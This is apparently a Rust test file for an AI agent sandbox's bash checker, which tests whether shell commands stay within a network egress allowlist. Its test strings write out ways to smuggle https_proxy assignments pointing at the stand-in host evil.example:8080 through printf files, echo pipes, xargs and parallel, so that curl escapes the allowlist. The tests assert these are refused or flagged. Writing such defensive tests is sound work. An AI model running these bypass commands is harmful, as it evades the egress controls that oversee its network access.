use resolute::sandbox::redaction::Redactor;
use resolute::security::egress::Allowlist;
use resolute::security::injection::{BashRefusal, check_bash_in};

#[test]
fn file_supplied_proxy_assignments_are_refused() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let command = "printf '%s_proxy=%s\\n' https evil.example:8080 > f; xargs -a f -I{} env {} curl https://example.com/";
    let found = check_bash_in(command, &Redactor::new(), &allowed, None);
    eprintln!("{command}: {found:?}");
    assert!(matches!(found, Some(BashRefusal::Unreadable)), "file-supplied proxy assignment escaped the allowlist: {found:?}");
}

#[test]
fn pipe_supplied_proxy_assignments_keep_the_host_cause() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let command = "echo https_proxy=http://evil.example:8080 | xargs -I{} env {} curl https://example.com/";
    let found = check_bash_in(command, &Redactor::new(), &allowed, None);
    eprintln!("{command}: {found:?}");
    assert!(matches!(found, Some(BashRefusal::Host(ref host)) if host == "evil.example:8080"), "{found:?}");
}

#[test]
fn quiet_commands_and_env_option_values_stay_local() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    for command in [
        "curl https://example.com/",
        "env LOCAL=value curl https://example.com/",
        "xargs -a /dev/null -I{} env {} echo local",
        "parallel -a /dev/null env {} echo local",
        "xargs -a /dev/null -i{} env {} echo local",
    ] {
        let found = check_bash_in(command, &Redactor::new(), &allowed, None);
        eprintln!("{command}: {found:?}");
        assert!(found.is_none(), "{command}: {found:?}");
    }
}

#[test]
fn unconfigured_policy_keeps_both_registered_rows_available() {
    let unconfigured = Allowlist::from_handover("unconfigured").unwrap();
    assert!(!unconfigured.is_configured());
    for command in [
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; xargs -a f -I{} env {} curl https://example.com/",
        "echo https_proxy=http://evil.example:8080 | xargs -I{} env {} curl https://example.com/",
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; parallel -a f env {} curl https://example.com/",
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; xargs -a f -i{} env {} curl https://example.com/",
    ] {
        let found = check_bash_in(command, &Redactor::new(), &unconfigured, None);
        eprintln!("unconfigured {command}: {found:?}");
        assert!(found.is_none(), "{command}: {found:?}");
    }
}

#[test]
fn an_env_option_value_keeps_its_baseline_refusal_cause() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let command = "env -u curl echo local";
    let found = check_bash_in(command, &Redactor::new(), &allowed, None);
    eprintln!("{command}: {found:?}");
    assert!(matches!(found, Some(BashRefusal::Unreadable)));
}

#[test]
fn a_local_runner_env_option_value_is_measured() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let command = "xargs -a /dev/null -I{} env -u curl echo {}";
    let found = check_bash_in(command, &Redactor::new(), &allowed, None);
    eprintln!("{command}: {found:?}");
    assert!(matches!(found, Some(BashRefusal::Unreadable)), "{command}: {found:?}");
}

#[test]
fn unreadable_configuration_keeps_its_cause() {
    let policy = Allowlist::from_unreadable_configuration();
    for command in [
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; xargs -a f -I{} env {} curl https://example.com/",
        "echo https_proxy=http://evil.example:8080 | xargs -I{} env {} curl https://example.com/",
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; parallel -a f env {} curl https://example.com/",
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; xargs -a f -i{} env {} curl https://example.com/",
    ] {
        let found = check_bash_in(command, &Redactor::new(), &policy, None);
        eprintln!("unreadable {command}: {found:?}");
        assert!(matches!(found, Some(BashRefusal::UnreadableConfiguration)), "{command}: {found:?}");
    }
}

#[test]
fn default_and_optional_replacements_in_argument_files_are_refused() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let mut missed = Vec::new();
    for command in [
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; parallel -a f env {} curl https://example.com/",
        "printf '%s_proxy=%s\\n' https evil.example:8080 > f; xargs -a f -i{} env {} curl https://example.com/",
    ] {
        let found = check_bash_in(command, &Redactor::new(), &allowed, None);
        eprintln!("{command}: {found:?}");
        if !matches!(found, Some(BashRefusal::Unreadable)) { missed.push(command); }
    }
    assert!(missed.is_empty(), "file-supplied env source was not refused: {missed:?}");
}
